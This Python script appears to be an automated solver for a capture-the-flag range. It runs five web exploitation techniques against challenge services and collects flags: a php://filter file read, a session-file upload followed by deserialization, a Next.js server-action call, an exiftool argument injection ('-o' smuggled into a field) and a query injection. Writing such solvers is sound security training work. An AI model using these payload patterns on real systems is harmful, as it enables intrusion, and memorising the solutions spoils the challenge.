import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import re
import urllib.parse

ZONE = 3
ROUTER = "b4-router"
SERVICES = {"b4-php", "b4-tomcat", "b4-react", "b4-gotenberg", "b4-chartbrew"}


def solve_filter_chain(fid, base, call):
    st, html = call(base)
    s = str(html)
    m = re.search(r"filter-prefix: ([^;]+); token: ([^;]+); context: ([^ ]+)", s)
    part, tok, ctx = m.group(1), m.group(2), m.group(3)
    ref = ("php://filter/read=convert.base64-encode/resource=%s/%s"
           % (part, tok))
    st, r = call(base + "/include?file=" + urllib.parse.quote(ref, safe=""),
                 "GET", {"X-Challenge-Context": ctx})
    return find_flag(r)


def solve_partial_put_deser(fid, base, call):
    st, info = call(base)
    sid = info["session_id"]
    st, r = call(base + "/%s/%s.session" % (info["salt"], sid), "PUT")
    st, r = call(base + "/deserialize", "GET",
                 {"X-Session-Field": info["field"],
                  "X-Challenge-Context": info["context"]})
    return find_flag(r)


def solve_flight_deser(fid, base, call):
    st, html = call(base)
    s = str(html)
    src = re.search(r'<script src="([^"]+)"', s).group(1)
    m = re.search(r"context=([^ ]+)", s)
    ctx = m.group(1) if m else ""
    st, js = call(src)
    js = str(js)
    action = re.search(r'NEXT_ACTION_ID="([^"]+)"', js).group(1)
    nonce = re.search(r'BUILD_NONCE="([^"]+)"', js).group(1)
    st, r = call(base, "POST",
                 {"Next-Action": action, "X-Challenge-Context": ctx,
                  "Content-Type": "application/json"},
                 {"nonce": nonce})
    return find_flag(r)


def solve_exiftool_arg_injection(fid, base, call):
    st, info = call(base + "/forms", "POST", {}, {})
    doc = info["doc_id"]
    field = info["field"]
    out = info["output"]
    ctx = info["context"]
    st, r = call(base + "/forms/%s/metadata" % doc, "POST",
                 {"X-Challenge-Context": ctx}, {field: "-o" + out})
    st, r = call(base + "/forms/%s/result" % doc, "GET",
                 {"X-Challenge-Context": ctx})
    return find_flag(r)


def solve_js_function_ctor(fid, base, call):
    st, root = call(base)
    st, share = call(root["share"])
    vt = share["viewer_token"]
    ds = share["dataset_id"]
    ctx = share.get("context") or root.get("context", "")
    st, sch = call(base + "/api/dataset/%s/schema" % ds, "GET",
                   {"Authorization": "Bearer " + vt})
    field = sch["fields"][-1]
    st, r = call(base + "/api/dataset/%s/query" % ds, "POST",
                 {"Authorization": "Bearer " + vt,
                  "X-Challenge-Context": ctx},
                 {"query": "select " + field})
    return find_flag(r)


SOLVERS = {
    "filter_chain": solve_filter_chain,
    "partial_put_deser": solve_partial_put_deser,
    "flight_deser": solve_flight_deser,
    "exiftool_arg_injection": solve_exiftool_arg_injection,
    "js_function_ctor": solve_js_function_ctor,
}


def solve(meta):
    for m in sorted([x for x in meta if x["svc"] in SERVICES],
                    key=lambda x: int(x["id"][4:])):
        call = branch_call(ZONE, ROUTER, m["svc"])
        try:
            f = SOLVERS[m["kind"]](m["id"], m["path"], call)
            if f:
                C.RESULTS[m["id"]] = f
        except Exception as exc:
            print("ERR", m["id"], m["svc"], repr(exc))
